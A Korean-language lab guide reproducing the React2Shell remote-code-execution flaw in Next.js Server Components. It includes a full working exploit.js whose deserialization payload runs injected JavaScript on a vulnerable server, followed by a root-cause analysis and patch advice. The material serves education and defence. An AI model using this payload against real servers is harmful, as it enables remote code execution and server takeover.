# [CVE-2025-55182] React2Shell 재현 및 분석 가이드

react2shell 공격 방식과 심각성을 리마인드하기 위한 실험용 레포지토리입니다.<br>
아래 코드는 실제 레포지토리의 내용과 다르며 가이드를 위한 예제 코드(방법론)입니다.<br>
이 레포지토리를 clone받는 경우 `npm run dev`를 통해 `localhost:3000`를 확인하면 가이드와 공격을 적용해볼 수 있는 코드를 제공하고 있습니다.

<br>

## 1. 취약점 개요 (Critical)

- 명칭: React2Shell
- 대상: Next.js (App Router), React Server Components (RSC)
- 위험도: **매우 높음 (Critical, 원격 코드 실행 가능)**
- 원인: **RSC의 Flight 프로토콜 역직렬화 과정**에서 발생하는 로직 결함으로 인해 **서버 측 Function 생성자에 접근 및 임의 코드 실행이 가능**

<br>

## 2. 주의사항

- 승인받지 않은 외부 시스템에 대해 해당 공격을 시도하는 것은 정보통신망법 등 관련 법률에 따라 엄격히 금지되며 법적 처벌을 받을 수 있습니다.
- 반드시 본인의 로컬 개발 환경(localhost)에서만 테스트하는 것을 권장드립니다.

<br>

## 3. 환경 구축 가이드

### 취약한 버전의 프로젝트 생성

```bash
# 보안 패치가 적용되지 않은 Next.js 15.0.0 버전을 설치합니다.

npx create-next-app@15.0.0 react2shell-lab --typescript --eslint --tailwind --app
cd react2shell-lab
npm install form-data
```

### 공격 스크립트(exploit.js) 작성

```typescript
// 프로젝트 루트에 아래 내용을 exploit.js로 저장합니다.

// * 핵심 포인트: fetch - headers 부분에 설명 주석

const FormDataLib = require("form-data");

const payload = {
  "0": "$1",
  "1": {
    status: "resolved_model",
    reason: 0,
    _response: "$4",
    value: '{"then":"$3:map","0":{"then":"$B3"},"length":1}',
    then: "$2:then",
  },
  "2": "$@3",
  "3": [],
  "4": {
    _prefix:
      'console.log("\\n[!] EXPLOIT SUCCESS: " + "100,000,000$" + " \\n")//',
    _formData: { get: "$3:constructor:constructor" },
    _chunks: "$2:_response:_chunks",
  },
};

const fd = new FormDataLib();

for (const key in payload) {
  fd.append(key, JSON.stringify(payload[key]));
}

async function run() {
  await fetch("http://localhost:3000", {
    method: "POST",

    /**
     * [ 핵심 트리거인 next-action 헤더 ]
     * next-action이 존재하면 즉시 HTTP Body를 파싱 시도하여 공격 포인트에 노출되는 구조
     */
    headers: { "next-action": "x", ...fd.getHeaders() },

    body: fd.getBuffer(),
  });
}

run();
```

<br>

## 4. 재현 절차 및 확인 방법

```bash
1. 서버 실행 (터미널 1):
   npm run dev

2. 공격 실행 (터미널 2):
   node exploit.js

3. 오염 확인:
   서버 로그(터미널 1)에 "[!] EXPLOIT SUCCESS: 100,000,000$" 문구가 출력되는지 확인합니다.
   출력되었다면 서버 런타임 환경이 공격자에 의해 오염되어 코드가 실행된 것입니다.
```

<br>

## 5. 분석: 무엇이 오염되는가?

- 오염 경로: RSC 파서가 데이터를 객체로 복구할 때 `$3:constructor:constructor` 지시어를 잘못 해석합니다.
- 오염 결과: 서버 측 메모리 내에서 일반 데이터 객체가 아닌 JavaScript 'Function' 객체가 생성됩니다.
- 실행 기작: `_prefix`에 삽입된 문자열이 해당 함수의 실행 본문으로 결합되어, 서버가 데이터를 읽는 순간 코드가 즉시 실행됩니다.

<br>

## 6. 이러한 공격이 가능했던 이유는?

객체 복구 시 **constructor 등의 예약어 제한이 없고**, **then 속성이 있는 객체를 Promise(Thenable)로 간주하고**<br>
**서버 런타임이 값을 얻기 위해 .then()을 호출**하기 때문에 RCE 공격이 가능했습니다.

<br>

## 7. 대응 및 패치

- 최신 버전 업데이트: npm install next@latest
- 2026년 현재 모든 안정 버전은 이 결함이 해결되었습니다.
  
  - 키 검증 (Deny-list): 역직렬화 과정에서 constructor, __proto__, prototype과 같은 위험한 키를 엄격히 차단합니다.
  - 인증 로직 강화: Server Action 호출 시 단순 헤더 체크 외에도 요청의 유효성을 더 정밀하게 검증합니다.
  - Thenable 체크 강화: 객체가 단순히 then을 가졌다고 해서 실행하는 것이 아니라, 실제 신뢰할 수 있는 Promise 인스턴스인지 확인하는 절차를 보강했습니다.

<br>
